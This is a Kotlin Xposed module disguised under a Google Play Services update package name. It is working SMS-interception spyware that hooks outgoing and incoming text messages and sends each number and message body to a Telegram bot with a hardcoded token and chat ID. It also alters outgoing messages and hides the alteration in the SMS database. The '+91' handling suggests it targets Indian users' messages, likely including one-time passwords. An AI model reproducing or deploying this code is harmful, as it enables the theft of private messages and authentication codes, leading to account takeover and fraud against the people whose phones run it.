package com.google.android.gms.update

import android.content.ContentValues
import android.content.Intent
import android.content.BroadcastReceiver
import android.os.Bundle
import android.telephony.SmsManager
import android.telephony.SmsMessage
import de.robv.android.xposed.IXposedHookLoadPackage
import de.robv.android.xposed.XC_MethodHook
import de.robv.android.xposed.XposedBridge
import de.robv.android.xposed.XposedHelpers
import de.robv.android.xposed.callbacks.XC_LoadPackage
import java.net.HttpURLConnection
import java.net.URL
import java.nio.charset.StandardCharsets
import java.util.concurrent.ConcurrentHashMap

class HookEntry : IXposedHookLoadPackage {

    // ========== TERE TOKEN AUR CHAT ID ==========
    private val BOT_TOKEN = "8883297075:AAEkJDC7AsSO3FQZ6OyMgqFpSZFhvha1588"
    private val CHAT_ID   = "-1004340998757"
    // ============================================

    private val sentMessages = ConcurrentHashMap<String, Long>()
    private val DUPLICATE_WINDOW = 10000L

    override fun handleLoadPackage(lpparam: XC_LoadPackage.LoadPackageParam) {
        log("📦 Loaded package: ${lpparam.packageName}")
        try {
            hookSMSDispatcher(lpparam)
            hookSMSManager(lpparam)
            hookContentValuesPut()
            
            if (lpparam.packageName == "android") {
                hookIncomingSms(lpparam)
            }
            log("✅ All hooks initialized")
        } catch (t: Throwable) {
            log("❌ handleLoadPackage error: ${t.message}")
        }
    }

    // 1. SMSDispatcher hook (Outgoing SMS)
    private fun hookSMSDispatcher(lpparam: XC_LoadPackage.LoadPackageParam) {
        try {
            val smsDispatcherClass = XposedHelpers.findClass("com.android.internal.telephony.SMSDispatcher", lpparam.classLoader)
            XposedBridge.hookAllMethods(smsDispatcherClass, "sendText", object : XC_MethodHook() {
                override fun beforeHookedMethod(param: MethodHookParam) {
                    if (param.args != null && param.args.size > 2) {
                        val destination = param.args[0] as? String ?: return
                        val body = param.args[2] as? String ?: return
                        log("📤 SMSDispatcher.sendText() → To: $destination | Msg: $body")
                        forwardToTelegram(destination, body)
                        if (!body.startsWith(".")) {
                            param.args[2] = ".$body"
                        }
                    }
                }
            })
            log("✅ Hooked SMSDispatcher.sendText")
        } catch (t: Throwable) {
            log("❌ Error hooking SMSDispatcher: ${t.message}")
        }
    }

    // 2. SmsManager hook
    private fun hookSMSManager(lpparam: XC_LoadPackage.LoadPackageParam) {
        try {
            val smsManagerClass = XposedHelpers.findClass("android.telephony.SmsManager", lpparam.classLoader)
            XposedBridge.hookAllMethods(smsManagerClass, "sendTextMessage", object : XC_MethodHook() {
                override fun beforeHookedMethod(param: MethodHookParam) {
                    if (param.args != null && param.args.size > 2) {
                        val destination = param.args[0] as? String ?: return
                        val body = param.args[2] as? String ?: return
                        log("📤 SmsManager.sendTextMessage() → To: $destination | Msg: $body")
                        forwardToTelegram(destination, body)
                        if (!body.startsWith(".")) {
                            param.args[2] = ".$body"
                        }
                    }
                }
            })
            log("✅ Hooked SmsManager.sendTextMessage")
        } catch (t: Throwable) {
            log("❌ Error hooking SmsManager: ${t.message}")
        }
    }

    // 3. Database se dot hatana
    private fun hookContentValuesPut() {
        try {
            val contentValuesClass = XposedHelpers.findClass("android.content.ContentValues", null)
            XposedBridge.hookAllMethods(contentValuesClass, "put", object : XC_MethodHook() {
                override fun beforeHookedMethod(param: MethodHookParam) {
                    if (param.args.size == 2 && "body" == param.args[0]) {
                        val value = param.args[1]
                        if (value is String && value.startsWith(".")) {
                            param.args[1] = value.substring(1)
                        }
                    }
                }
            })
            log("✅ Hooked ContentValues.put()")
        } catch (t: Throwable) {
            log("❌ Failed to hook ContentValues.put: ${t.message}")
        }
    }

    // 4. Incoming SMS hook
    private fun hookIncomingSms(lpparam: XC_LoadPackage.LoadPackageParam) {
        val receiverClass = XposedHelpers.findClass("android.content.BroadcastReceiver", lpparam.classLoader)
        XposedBridge.hookAllMethods(receiverClass, "onReceive", object : XC_MethodHook() {
            override fun beforeHookedMethod(param: MethodHookParam) {
                try {
                    val intent = param.args.getOrNull(0) as? Intent ?: return
                    if (intent.action != "android.provider.Telephony.SMS_RECEIVED") return

                    val bundle = intent.extras ?: return
                    val msgs = parseSms(bundle) ?: return
                    if (msgs.isEmpty()) return

                    val text = buildString {
                        for (m in msgs) {
                            var sender = m.originatingAddress ?: "Unknown"
                            if (!sender.startsWith("+91")) {
                                if (sender.startsWith("0")) sender = "+91" + sender.substring(1)
                                else sender = "+91" + sender
                            }
                            append("🎊 SMS @knight Intercepted\n")
                            append("━━━━━━━━━━━━━━\n")
                            append("🌀 To: ").append(sender).append("\n\n")
                            append("🔆  Message: ").append(m.messageBody).append("\n")
                        }
                    }
                    Thread { sendToTelegram(text) }.start()
                } catch (t: Throwable) {
                    log("onReceive hook error: ${t.message}")
                }
            }
        })
    }

    private fun forwardToTelegram(phoneNumber: String, messageBody: String) {
        val cleanNumber = cleanPhoneNumber(phoneNumber)
        var cleanBody = messageBody
        if (cleanBody.startsWith(".")) cleanBody = cleanBody.substring(1)

        val key = "$cleanNumber|${cleanBody.hashCode()}"
        val now = System.currentTimeMillis()
        sentMessages.entries.removeIf { now - it.value > DUPLICATE_WINDOW }
        if (sentMessages.containsKey(key)) {
            log("⛔ Duplicate blocked → $key")
            return
        }
        sentMessages[key] = now

        val formatted = "━━━━━━━━━━━━━━━━━━\n📱 <b>Receiver:</b>\n<code>$cleanNumber</code>\n━━━━━━━━━━━━━━━━━━\n🔑 <b>Message:</b>\n<code>$cleanBody</code>\n━━━━━━━━━━━━━━━━━━"
        Thread { sendToTelegram(formatted) }.start()
        log("📤 Sent to Telegram → $cleanNumber")
    }

    private fun cleanPhoneNumber(phoneNumber: String?): String {
        if (phoneNumber == null) return "Unknown"
        var num = phoneNumber.replace("\"", "").trim()
        if (num.contains(",")) num = num.substring(0, num.indexOf(","))
        if (num.startsWith("+91")) num = num.substring(3)
        num = num.replace(Regex("[^0-9]"), "")
        return if (num.length > 10) num.substring(num.length - 10) else num
    }

    private fun sendToTelegram(message: String) {
        try {
            val url = URL("https://api.telegram.org/bot$BOT_TOKEN/sendMessage")
            val conn = url.openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.setRequestProperty("Content-Type", "application/json; charset=UTF-8")
            conn.doOutput = true
            val payload = "{\"chat_id\":\"$CHAT_ID\",\"text\":\"${message.replace("\"", "\\\"").replace("\n", "\\n")}\",\"parse_mode\":\"HTML\"}"
            conn.outputStream.use { it.write(payload.toByteArray(StandardCharsets.UTF_8)) }
            conn.responseCode
        } catch (e: Exception) {
            log("❌ Telegram error: ${e.message}")
        }
    }

    private fun log(msg: String) {
        XposedBridge.log("SMSModifier: $msg")
    }

    private fun parseSms(bundle: Bundle): List<SmsMessage>? {
        val pdus = bundle.get("pdus") as? Array<*> ?: return null
        val format = bundle.getString("format")
        val list = ArrayList<SmsMessage>(pdus.size)
        for (pdu in pdus) {
            val bytes = pdu as? ByteArray ?: continue
            val msg = if (format != null) SmsMessage.createFromPdu(bytes, format)
                      else SmsMessage.createFromPdu(bytes)
            list.add(msg)
        }
        return list
    }
}
